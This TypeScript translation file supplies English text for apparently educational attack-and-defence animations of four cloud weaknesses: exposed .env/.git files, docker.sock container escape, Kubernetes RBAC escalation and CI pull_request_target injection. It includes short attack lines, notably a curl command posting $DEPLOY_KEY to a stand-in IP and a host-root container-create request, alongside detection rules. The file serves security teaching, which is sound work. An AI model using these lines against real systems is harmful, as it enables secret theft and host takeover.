import type { CompactEnTranslation } from "../types";

export const CLOUD_PACK_EN_1: Record<string, CompactEnTranslation> = {
  "exposed-env-git": {
    subtitle: "API secrets & source code leaked via HTTP",
    fullName: "Exposed .env & .git Repository Secret Disclosure",
    description:
      "The web server serves the project root directory directly without blocking hidden files (dotfiles), allowing GET /.env to leak database passwords and API keys.",
    targetLabel: "Static / Web Root Server",
    mitigationSummary: "Block Dotfiles & Exclude .git/.env from Deploys",
    nodeNames: {
      attacker: { name: "Attacker" },
      internet: { address: "Public Route" },
    },
    attackFlow: {
      step1Title: "Scan /.env and /.git/HEAD",
      step1Summary: "Automated bots probe sensitive configuration paths",
      step1Detail:
        "The attacker sends GET /.env and GET /.git/config requests to the root domain.",
      step1Badge: "DOTFILE SCAN",
      step2Title: "API Keys & DB Passwords Downloaded",
      step2Summary: ".env file served in plaintext (200 OK)",
      step2Detail:
        "The server returns the contents of .env containing DATABASE_URL and production secret keys.",
      step2Badge: "SECRET LEAKED",
      packet1Label: "GET /.env HTTP/1.1",
      packet1Info: "Accessing hidden configuration file in the web root",
      packet1Size: "160 B",
      packet2Label: "200 OK (DB_PASS=... JWT_SECRET=...)",
      packet2Info: "Application environment secrets exposed publicly",
      packet2Size: "840 B",
      httpHighlightLabel: "Exposed Secret File",
      httpHighlightExplanation:
        "Dotfiles containing credentials must never reside inside the public web root.",
      outroTitle: "All Application Secrets Leaked",
      outroSubtitle: "A single .env file is enough to compromise the database",
      outroSummary:
        "Immediately rotate all exposed secrets, strip .git/.env from deployment artifacts, and block dotfile access.",
    },
    defendFlow: {
      stepTitle: "Isolate Build Artifacts & Block Dotfiles",
      stepSummary: "Requests to /.env and /.git return 404/403",
      stepDetail:
        "Only the dist/public folder is deployed; environment secrets are injected via a secret manager and Nginx blocks '/.'.",
      guardBadge: "DOTFILE DENY",
      sensor: "Web Proxy + Secret Scanner",
      ruleName: "Block Hidden File Access (.env, .git)",
      matchedInput: "GET /.env | GET /.git/config",
      explanation:
        "Storing secrets in runtime environment variables (never in webroot files) and blocking dotfiles closes this classic leak.",
      mitigationHint: "Enable pre-commit secret scanning (gitleaks) in CI/CD.",
      blockPacketLabel: "404 Not Found (Dotfile Blocked)",
      blockInfo: "Dotfile access denied at the edge",
      outroTitle: "Configuration Files Protected",
      outroSubtitle: "No credentials in the public web directory",
      outroSummary:
        "Clean deployment artifacts combined with a secret manager keep sensitive credentials safe.",
    },
    mitigation: {
      title: "Block dot-prefixed (.) files and never place .env in the webroot",
      vulnerableSnippet: `root /var/www/project; # includes .env and .git`,
      explanation: "The document root should only point to the public assets directory.",
    },
  },
  "docker-socket-escape": {
    subtitle: "Take over the host via /var/run/docker.sock",
    fullName: "Container Escape via Mounted Docker Socket",
    description:
      "The application container is mounted with /var/run/docker.sock. An attacker who gains a shell inside the container calls the Docker API to launch a new --privileged container mounting the host root filesystem.",
    targetLabel: "Container + Docker Daemon Host",
    mitigationSummary: "Never Mount docker.sock + Run Rootless",
    nodeNames: {
      "web-server": { name: "App Container" },
    },
    attackFlow: {
      step1Title: "Access Docker Daemon via Socket Mount",
      step1Summary: "POST /containers/create with Binds: ['/: /host']",
      step1Detail:
        "The attacker sends an HTTP request to unix:///var/run/docker.sock to spawn a new container bind-mounting the host '/' filesystem.",
      step1Badge: "SOCKET ABUSE",
      step2Title: "Privileged Container Takes Over Host",
      step2Summary: "Full read/write access to host root filesystem",
      step2Detail:
        "From inside the newly spawned container, the attacker reads SSH keys and credentials across the entire node.",
      step2Badge: "HOST ESCAPE",
      packet1Label: "POST /containers/create (Binds: /:/host)",
      packet1Info: "Requesting Docker Daemon to create a container mounting host root",
      packet1Size: "320 B",
      packet2Label: "Host /etc/shadow & Secrets Read",
      packet2Info: "Container breaks out of isolation and compromises the host",
      packet2Size: "2.4 KB",
      outroTitle: "Container Escape to Host Succeeded",
      outroSubtitle: "Access to docker.sock is equivalent to root on the host",
      outroSummary:
        "Never mount /var/run/docker.sock into production or web-facing containers.",
    },
    defendFlow: {
      stepTitle: "Remove Socket Mount & Enforce Rootless / Seccomp",
      stepSummary: "Containers run non-root with no access to the host daemon",
      stepDetail:
        "Admission policies forbid hostPath /var/run/docker.sock, and containers run as a non-root user with all capabilities dropped.",
      guardBadge: "NO SOCKET",
      sensor: "Runtime Container Security + OPA",
      ruleName: "Forbid docker.sock Mounts & Privileged Containers",
      matchedInput: "Mount /var/run/docker.sock or privileged=true",
      explanation:
        "Without access to the daemon socket or the privileged flag, container processes remain confined within Linux namespaces.",
      mitigationHint:
        "For CI/CD builds inside containers, use Kaniko or rootless BuildKit.",
      blockPacketLabel: "Denied by PodSecurity / OPA Gatekeeper",
      blockInfo: "Container deployment with socket mount rejected",
      outroTitle: "Container Isolation Preserved",
      outroSubtitle: "Host protected from container escape",
      outroSummary:
        "Removing the docker.sock mount and running non-root containers preserves the isolation boundary.",
    },
    mitigation: {
      title: "Remove the docker.sock volume and run containers unprivileged",
      explanation:
        "Removing access to the Docker daemon socket prevents containers from controlling the host.",
    },
  },
  "k8s-rbac-privesc": {
    subtitle: "Escalate to cluster-admin via Pod bind/create permissions",
    fullName: "Kubernetes RBAC Privilege Escalation (Pod / ClusterRoleBinding)",
    description:
      "A ServiceAccount has excessive permissions such as pods/create or rolebindings/create. An attacker creates a new pod using an admin ServiceAccount or reads Secrets from other namespaces.",
    targetLabel: "Kubernetes API Server",
    mitigationSummary: "Least-Privilege RBAC + Pod Security Standards",
    nodeNames: {
      "web-server": { name: "Compromised Pod" },
    },
    attackFlow: {
      step1Title: "Create Pod with Admin ServiceAccount",
      step1Summary: "Current SA holds pods/create permission",
      step1Detail:
        "The attacker submits a Pod manifest specifying serviceAccountName: cluster-admin-sa to the K8s API.",
      step1Badge: "POD CREATE",
      step2Title: "Read All Secrets Across the Cluster",
      step2Summary: "cluster-admin token extracted from the new pod",
      step2Detail:
        "Through the newly created pod, the attacker reads all Kubernetes Secrets, including production credentials.",
      step2Badge: "CLUSTER OWNED",
      packet1Label: "POST /api/v1/namespaces/prod/pods",
      packet1Info: "Creating a pod bound to a high-privilege ServiceAccount",
      packet1Size: "640 B",
      packet2Label: "GET /api/v1/secrets (All Namespaces)",
      packet2Info: "Reading all cluster secrets from the API Server",
      packet2Size: "4.8 KB",
      outroTitle: "Full Kubernetes Cluster Compromised",
      outroSubtitle: "pods/create permission leads directly to Secrets access",
      outroSummary:
        "Enforce least-privilege RBAC, disable automountServiceAccountToken when unneeded, and enable Pod Security Admission.",
    },
    defendFlow: {
      stepTitle: "Minimal RBAC + Restricted Pod Security",
      stepSummary: "Application ServiceAccount cannot create Pods or Bindings",
      stepDetail:
        "The admission controller blocks pod/rolebinding creation by app ServiceAccounts and isolates namespaces with NetworkPolicies.",
      guardBadge: "RBAC STRICT",
      sensor: "K8s Audit + OPA Gatekeeper",
      ruleName: "Deny RBAC Escalation & Unnecessary ServiceAccounts",
      matchedInput: "SA web-app attempted pods/create in namespace prod",
      explanation:
        "Minimal RBAC ensures the web app pod can only read ConfigMaps explicitly intended for it.",
      mitigationHint:
        "Set automountServiceAccountToken: false for pods that do not call the K8s API.",
      blockPacketLabel: "403 Forbidden (RBAC Denied)",
      blockInfo: "K8s API Server rejected unauthorized pod creation",
      outroTitle: "Kubernetes Cluster Remains Secure",
      outroSubtitle: "RBAC privilege escalation blocked",
      outroSummary:
        "Regular RBAC audits and Pod Security Standards enforce access boundaries between workloads.",
    },
    mitigation: {
      title: "Disable token automounting & restrict RBAC permissions",
      secureSnippet: `automountServiceAccountToken: false\n# Grant only the "get" verb on the specific resources required`,
      explanation:
        "Removing wildcard '*' and 'create' verbs on pods closes the privilege escalation path.",
    },
  },
  "cicd-pr-injection": {
    subtitle: "Pull Request workflow injection in the pipeline",
    fullName: "CI/CD Pull Request Workflow Injection (pull_request_target)",
    description:
      "The CI workflow uses the pull_request_target trigger and checks out PR code from an external fork. Executing the build script immediately leaks deployment secrets externally.",
    targetLabel: "CI/CD Runner & Secrets",
    mitigationSummary: "Avoid Fork Checkout in pull_request_target",
    nodeNames: {
      attacker: { name: "Attacker" },
      internet: { address: "Public Route" },
      "c2-server": { name: "Attacker Server" },
    },
    attackFlow: {
      step1Title: "Open Fork PR with Malicious Build Script",
      step1Summary: "Modifying package.json / test scripts",
      step1Detail:
        "The attacker submits a Pull Request containing a script that reads the DEPLOY_KEY environment variable.",
      step1Badge: "POISONED PR",
      step2Title: "Runner Exfiltrates Deploy Secret",
      step2Summary: "Production secrets leaked during CI execution",
      step2Detail:
        "Because pull_request_target has access to the base repository's secrets, the PR code exfiltrates cloud keys.",
      step2Badge: "CI KEY LEAKED",
      packet1Label: "Trigger pull_request_target + checkout PR",
      packet1Info: "Runner executes untrusted script with secret access",
      packet1Size: "480 B",
      packet2Label: "curl -X POST https://198.51.100.99 ($DEPLOY_KEY)",
      packet2Info: "Production keys exfiltrated out of the CI runner",
      packet2Size: "260 B",
      outroTitle: "CI/CD Secrets Stolen",
      outroSubtitle: "Untrusted code executed in a high-privilege context",
      outroSummary:
        "Use standard pull_request (no secrets for forks) or require maintainer approval alongside short-lived OIDC tokens.",
    },
    defendFlow: {
      stepTitle: "Isolate Fork PRs & Use Short-Lived OIDC Tokens",
      stepSummary: "External PRs run without secrets & require approval",
      stepDetail:
        "The pipeline separates PR builds (secretless) from deployment stages (restricted to protected main branches).",
      guardBadge: "PR SANDBOX",
      sensor: "CI Policy + Egress Filter",
      ruleName: "Block Fork Code Checkout in Secret Contexts",
      matchedInput: "pull_request_target with untrusted PR head checkout",
      explanation:
        "Pull requests from external contributors must never receive access to deployment secrets or write-scoped tokens.",
      mitigationHint:
        "Use OIDC Federation (GitHub → Cloud IAM) instead of static access keys.",
      blockPacketLabel: "Workflow Held · Awaiting Maintainer Review",
      blockInfo: "Secrets are not injected into external PR runs",
      outroTitle: "CI/CD Pipeline Protected",
      outroSubtitle: "Secrets safe from untrusted PR contributions",
      outroSummary:
        "Separating PR build permissions and using short-lived OIDC tokens secures the release supply chain.",
    },
    mitigation: {
      title: "Use pull_request (no secrets for forks) & protect deploy branches",
      secureSnippet: `on: pull_request # fork PRs run read-only without access to secrets`,
      explanation:
        "The pull_request event does not expose repository secrets to PRs from forks.",
    },
  },
};
